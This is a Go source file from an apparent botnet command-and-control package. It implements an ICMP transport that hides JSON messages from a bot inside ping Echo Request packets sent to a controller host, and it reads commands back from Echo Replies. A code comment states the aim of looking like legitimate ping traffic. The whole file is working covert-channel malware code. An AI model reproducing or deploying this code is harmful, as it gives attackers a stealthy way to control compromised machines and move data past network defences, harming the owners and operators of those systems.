package c2

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"net"
	"sync"
	"time"
)

type ICMPLayer struct {
	botID     string
	target    string
	conn      net.Conn
	mu        sync.Mutex
	connected bool
	recvCh    chan *Message
	seq       uint16
}

func NewICMPLayer(botID, target string) *ICMPLayer {
	return &ICMPLayer{
		botID:  botID,
		target: target,
		recvCh: make(chan *Message, 64),
	}
}

func (i *ICMPLayer) Name() string { return "icmp" }

func (i *ICMPLayer) Connect() error {
	i.mu.Lock()
	defer i.mu.Unlock()

	conn, err := net.DialTimeout("ip4:icmp", i.target, 10*time.Second)
	if err != nil {
		return fmt.Errorf("icmp dial: %w (raw socket requires root or CAP_NET_RAW)", err)
	}
	i.conn = conn
	i.connected = true
	go i.readLoop()
	return nil
}

func (i *ICMPLayer) Send(msg *Message) error {
	i.mu.Lock()
	defer i.mu.Unlock()
	if !i.connected || i.conn == nil {
		return fmt.Errorf("icmp not connected")
	}

	data, _ := json.Marshal(msg)
	i.seq++

	// Build ICMP Echo Request (Type 8, Code 0)
	pkt := buildICMPEcho(i.seq, data)
	_, err := i.conn.Write(pkt)
	return err
}

// buildICMPEcho constructs an ICMP Echo Request packet with the payload
// hidden in the data section, matching how legitimate ping traffic looks.
func buildICMPEcho(seq uint16, payload []byte) []byte {
	// ICMP header: Type(1) + Code(1) + Checksum(2) + ID(2) + Seq(2)
	hdrLen := 8
	pkt := make([]byte, hdrLen+len(payload))
	pkt[0] = 8 // Echo Request
	pkt[1] = 0 // Code
	// ID = low 16 bits of PID
	binary.BigEndian.PutUint16(pkt[4:6], uint16(seq^0x1337))
	binary.BigEndian.PutUint16(pkt[6:8], seq)
	copy(pkt[hdrLen:], payload)

	// Checksum
	csum := icmpChecksum(pkt)
	binary.BigEndian.PutUint16(pkt[2:4], csum)
	return pkt
}

func icmpChecksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i+1 < len(data); i += 2 {
		sum += uint32(binary.BigEndian.Uint16(data[i : i+2]))
	}
	if len(data)%2 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	for sum>>16 != 0 {
		sum = (sum & 0xFFFF) + (sum >> 16)
	}
	return ^uint16(sum)
}

func (i *ICMPLayer) Receive() (*Message, error) {
	select {
	case msg := <-i.recvCh:
		return msg, nil
	case <-time.After(60 * time.Second):
		return nil, fmt.Errorf("timeout")
	}
}

func (i *ICMPLayer) readLoop() {
	buf := make([]byte, 1500)
	for {
		i.mu.Lock()
		conn := i.conn
		i.mu.Unlock()
		if conn == nil {
			return
		}

		conn.SetReadDeadline(time.Now().Add(10 * time.Second))
		n, err := conn.Read(buf)
		if err != nil {
			continue
		}
		// Raw socket: IP header (20 bytes) + ICMP header (8 bytes) + payload
		if n < 28 {
			continue
		}
		icmpData := buf[20:n] // skip IP header
		if icmpData[0] != 0 { // not Echo Reply
			continue
		}
		payload := icmpData[8:] // skip ICMP header

		var msg Message
		if json.Unmarshal(payload, &msg) != nil {
			continue
		}
		select {
		case i.recvCh <- &msg:
		default:
		}
	}
}

func (i *ICMPLayer) Close() error {
	i.mu.Lock()
	defer i.mu.Unlock()
	i.connected = false
	if i.conn != nil {
		return i.conn.Close()
	}
	return nil
}

func (i *ICMPLayer) IsConnected() bool {
	i.mu.Lock()
	defer i.mu.Unlock()
	return i.connected
}
